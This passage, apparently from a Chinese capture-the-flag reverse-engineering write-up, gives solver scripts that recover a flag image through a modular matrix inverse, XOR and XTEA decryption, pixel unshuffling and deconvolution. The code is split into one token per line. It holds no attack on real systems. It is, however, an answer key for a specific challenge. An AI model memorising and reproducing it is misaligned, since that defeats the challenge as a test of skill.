=
 
[
]
 
#略

cuda_tbox 
=
 
[
]
 
#略

val_list 
=
 
[
]

def
 
mod_inverse
(
a
,
 m
)
:

 g
,
 x
,
 y 
=
 extended_gcd
(
a
,
 m
)

 
if
 g 
!=
 
1
:

 
return
 
None
 
# 逆元不存在

 
else
:

 
return
 x 
%
 m

def
 
extended_gcd
(
a
,
 b
)
:

 
if
 a 
==
 
0
:

 
return
 
(
b
,
 
0
,
 
1
)

 
else
:

 g
,
 y
,
 x 
=
 extended_gcd
(
b 
%
 a
,
 a
)

 
return
 
(
g
,
 x 
-
 
(
b 
//
 a
)
 
*
 y
,
 y
)

def
 
matrix_inverse_mod_numpy
(
A
,
 mod
)
:

 n 
=
 A
.
shape
[
0
]

 aug 
=
 np
.
hstack
(
(
A
,
 np
.
eye
(
n
,
 dtype
=
np
.
int32
)
)
)

 
for
 col 
in
 
range
(
n
)
:

 
# 寻找主元

 pivot 
=
 
None

 
for
 r 
in
 
range
(
col
,
 n
)
:

 
if
 aug
[
r
,
 col
]
 
%
 mod 
!=
 
0
 
and
 np
.
gcd
(
aug
[
r
,
 col
]
,
 mod
)
 
==
 
1
:

 pivot 
=
 r
 
break

 
if
 pivot 
is
 
None
:

 
return
 
None

 
# 交换行

 aug
[
[
col
,
 pivot
]
]
 
=
 aug
[
[
pivot
,
 col
]
]

 
# 计算逆元并归一化

 inv 
=
 mod_inverse
(
aug
[
col
,
 col
]
,
 mod
)

 
if
 inv 
is
 
None
:

 
return
 
None

 aug
[
col
]
 
=
 
(
aug
[
col
]
 
*
 inv
)
 
%
 mod
 
# 消元

 
for
 r 
in
 
range
(
n
)
:

 
if
 r 
!=
 col
:

 factor 
=
 aug
[
r
,
 col
]

 aug
[
r
]
 
=
 
(
aug
[
r
]
 
-
 factor 
*
 aug
[
col
]
)
 
%
 mod
 
# 提取逆矩阵

 inv_A 
=
 aug
[
:
,
 n
:
]
.
astype
(
np
.
int32
)
 
%
 mod
 
return
 inv_A

rsbox 
=
 
[
0
]
 
*
 
256

l2tbox 
=
 
[
0
]
 
*
 
65536

total_threads 
=
 
256

def
 
r2
(
input_data
,
 output_data
,
 tid
,
 bid
)
:

 output_data
[
bid
*
256
 
+
 tid
]
 
=
 input_data
[
l2tbox
[
bid
*
256
 
+
 tid
]
]

def
 
main
(
)
:

 
with
 
open
(
"E:/Desktop/reverse/middle_flag.bmp"
,
 
"rb"
)
 
as
 fp
:

 head 
=
 
bytearray
(
fp
.
read
(
54
+
1024
)
)

 in_data 
=
 
bytearray
(
fp
.
read
(
0x10000
)
)

 
 
# 预计算val_list

 
print
(
"Precomputing val_list..."
)

 val_list
.
clear
(
)

 
for
 i 
in
 tqdm
(
range
(
256
)
)
:

 t 
=
 
[
]

 sbox_val 
=
 cuda_sbox
[
i
]

 
for
 j 
in
 
range
(
256
)
:

 t
.
append
(
sbox_val
)

 sbox_val 
=
 
(
sbox_val 
*
 
5
 
+
 
17
)
 
&
 
0xFF

 val_list
.
append
(
t
)

 
 
# 构造系数矩阵A

 
print
(
"Constructing coefficient matrix A..."
)

 A 
=
 np
.
zeros
(
(
256
,
 
256
)
,
 dtype
=
np
.
int32
)

 
for
 k 
in
 tqdm
(
range
(
256
)
)
:

 
for
 j 
in
 
range
(
256
)
:

 A
[
k
,
 j
]
 
=
 cuda_tbox
[
val_list
[
k
]
[
j
]
]

 
 
# 计算逆矩阵

 
print
(
"Calculating inverse matrix..."
)

 inv_A 
=
 matrix_inverse_mod_numpy
(
A
,
 
256
)

 
 
if
 inv_A 
is
 
not
 
None
:

 
print
(
"Using matrix inverse for fast solving..."
)

 
# 将in_data转换为NumPy数组以加速处理

 in_data_np 
=
 np
.
frombuffer
(
in_data
,
 dtype
=
np
.
uint8
)
.
astype
(
np
.
int32
)

 
# 处理每个块

 
for
 i 
in
 tqdm
(
range
(
256
)
)
:

 ct 
=
 in_data_np
[
i
*
256
 
:
 
(
i
+
1
)
*
256
]

 x 
=
 
(
inv_A @ ct
)
 
%
 
256

 in_data
[
i
*
256
 
:
 
(
i
+
1
)
*
256
]
 
=
 x
.
astype
(
np
.
uint8
)
.
tobytes
(
)

 
else
:

 
print
(
"Matrix A is singular. Using Gaussian elimination per block..."
)

 
 
# 写入文件

 
with
 
open
(
"E:/Desktop/reverse/high_flag.bmp"
,
 
"wb"
)
 
as
 fp
:

 fp
.
write
(
head
)

 fp
.
write
(
in_data
)

if
 __name__ 
==
 
"__main__"
:

 main
(
)
```

异或及XTEA解密：

```cpp
#
include
 
<stdio.h>

#
include
 
<stdlib.h>

#
include
 
<string.h>

#
include
 
<windows.h>

#
include
 
<ctype.h>

#
include
 
<stdint.h>

#
include
 
<omp.h>

#
include
"box.h"

int
 total_threads
=
256
;

uint8_t
 rsbox
[
256
]
=
{
}
;

uint8_t
 tacn
[
65536
]
=
{
}
;

void
 
r3
(
uint8_t
*
 input
,
 
uint32_t
 tid
,
 
uint32_t
 bid
)
{

 
//printf("dec %d\n",tid);

 
uint32_t
 global_idx 
=
 bid 
*
 total_threads 
+
 tid
;

 input
[
global_idx
]
^=
(
bid
&
tid
)
;

}

void
 
r4
(
uint8_t
*
 input
,
 
uint32_t
 tid
,
 
uint32_t
 bid
)
{

 
uint32_t
 global_idx 
=
 bid 
*
 total_threads 
+
 tid
;

 
if
 
(
(
tid 
&
 
7
)
 
==
 
0
)
 
{

 
uint32_t
 state
[
2
]
 
=
 
{
*
(
(
uint32_t
*
)
(
input 
+
 global_idx
)
)
,
 
 
*
(
(
uint32_t
*
)
(
input 
+
 global_idx 
+
 
4
)
)
}
;

 
uint32_t
 key 
=
 
1786956040
 
+
 
(
uint32_t
)
(
-
1708609273
)
 
*
 
3238567
;

 
 
for
 
(
int
 i 
=
 
3238566
;
 i 
>=
 
0
;
 i
--
)
 
{

 key 
-=
 
(
uint32_t
)
(
-
1708609273
)
;

 state
[
0
]
 
+=
 
(
(
state
[
1
]
 
<<
 
4
)
 
+
 
621668851
)
 
^
 
 
(
key 
+
 state
[
1
]
)
 
^
 
 
(
(
state
[
1
]
 
>>
 
5
)
 
+
 
(
uint32_t
)
(
-
862448841
)
)
;

 
 state
[
1
]
 
-=
 
(
(
state
[
0
]
 
<<
 
4
)
 
+
 
1386807340
)
 
^
 
 
(
(
state
[
0
]
 
>>
 
5
)
 
+
 
2007053320
)
 
^
 
 
(
state
[
0
]
 
+
 key
)
;

 
}

 
*
(
(
uint32_t
*
)
(
input 
+
 global_idx
)
)
 
=
 state
[
0
]
;

 
*
(
(
uint32_t
*
)
(
input 
+
 global_idx 
+
 
4
)
)
 
=
 state
[
1
]
;

 
}

}

void
 
r5
(
uint8_t
*
 input
,
 
uint32_t
 tid
,
 
uint32_t
 bid
)
{

 
uint32_t
 global_idx 
=
 bid 
*
 total_threads 
+
 tid
;

 input
[
global_idx
]
 
^=
 
(
bid
|
tid
)
;

}

int
 
main
(
)
 
{

 FILE
*
 fp
=
fopen
(
"E:\\Desktop\\reverse\\high_flag.bmp"
,
"rb"
)
;

 
uint8_t
 head
[
55
]
=
{
}
,
td
[
1024
]
=
{
}
,
data
[
0x10000
]
=
{
}
;

 
uint8_t
 in
[
0x10000
]
=
{
}
,
out
[
0x10000
]
=
{
}
;

 
fread
(
head
,
1
,
54
,
fp
)
;

 
fread
(
td
,
1
,
1024
,
fp
)
;

 
fread
(
data
,
1
,
0x10000
,
fp
)
;

 
fclose
(
fp
)
;

 
printf
(
"processing r3\n"
)
;

 
#
pragma
 
omp parallel 
for

 
for
(
int
 i
=
255
;
i
>=
0
;
i
--
)
{

 
for
(
int
 j
=
255
;
j
>=
0
;
j
--
)
{

 
r3
(
data
,
j
,
i
)
;

 
}

 
}

 
printf
(
"processing r4\n"
)
;

 
#
pragma
 
omp parallel 
for

 
for
(
int
 i
=
255
;
i
>=
0
;
i
--
)
{

 
for
(
int
 j
=
255
;
j
>=
0
;
j
--
)
{

 
r4
(
data
,
j
,
i
)
;

 
}

 
}

 
printf
(
"processing r5\n"
)
;

 
#
pragma
 
omp parallel 
for

 
for
(
int
 i
=
255
;
i
>=
0
;
i
--
)
{

 
for
(
int
 j
=
255
;
j
>=
0
;
j
--
)
{

 
r5
(
data
,
j
,
i
)
;

 
}

 
}

 fp
=
fopen
(
"E:\\Desktop\\reverse\\higher_flag.bmp"
,
"wb"
)
;

 
fwrite
(
head
,
1
,
54
,
fp
)
;

 
fwrite
(
td
,
1
,
1024
,
fp
)
;

 
fwrite
(
data
,
1
,
0x10000
,
fp
)
;

 
fclose
(
fp
)
;

}
```

像素移位的恢复：

```python
cuda_sbox 
=
 
[
]
 
#略

cuda_tbox 
=
 
[
]
 
#略

l2tbox 
=
 
[
0
]
 
*
 
65536

total_threads 
=
 
256

def
 
r2
(
input_data
,
 output_data
,
 tid
,
 bid
)
:

 output_data
[
bid
*
256
 
+
 tid
]
 
=
 input_data
[
l2tbox
[
bid
*
256
 
+
 tid
]
]

def
 
main
(
)
:

 out_data 
=
 
bytearray
(
0x10000
)

 
with
 
open
(
"E:/Desktop/reverse/higher_flag.bmp"
,
 
"rb"
)
 
as
 fp
:

 head 
=
 
bytearray
(
fp
.
read
(
54
+
1024
)
)

 in_data 
=
 
bytearray
(
fp
.
read
(
0x10000
)
)

 
 
# 初始化l2tbox

 
for
 i 
in
 
range
(
256
)
:

 
for
 j 
in
 
range
(
256
)
:

 result_idx 
=
 cuda_sbox
[
j 
%
 
256
]
 
*
 total_threads 
+
 cuda_sbox
[
i 
%
 
256
]

 l2tbox
[
i
*
256
 
+
 j
]
 
=
 result_idx
 
 
# 处理r2

 
for
 i 
in
 
range
(
65536
)
:

 r2
(
in_data
,
 out_data
,
 i 
%
 
256
,
 i 
//
 
256
)

 
 
# 写入文件

 
with
 
open
(
"E:/Desktop/reverse/highest_flag.bmp"
,
 
"wb"
)
 
as
 fp
:

 fp
.
write
(
head
)

 fp
.
write
(
out_data
)

if
 __name__ 
==
 
"__main__"
:

 main
(
)
```

反卷积：

```python
img 
=
 imread
(
'E:\\Desktop\\reverse\\highest_flag.bmp'
)
;

img 
=
 im2double
(
img
)
;

cuda_motion 
=
 
[
]
;
 
%
略

psf 
=
 reshape
(
cuda_motion
,
 
[
16
,
 
16
]
)
'
;

psf 
=
 psf 
/
 
sum
(
psf
(
:
)
)
;

padded_img 
=
 padarray
(
img
,
 
[
15
,
 
15
]
,
 
'replicate'
,
 
'post'
)
;

H 
=
 psf2otf
(
psf
,
 size
(
padded_img
)
)
;

recovered_img 
=
 deconvlucy
(
padded_img
,
 psf
,
 
50
)
;

result 
=
 recovered_img
(
1
:
size
(
img
,
1
)
,
 
1
:
size
(
img
,
2
)
)
;

figure
;

imshow
(
result
)
;
 title
(
'恢复结果'
)
;
```
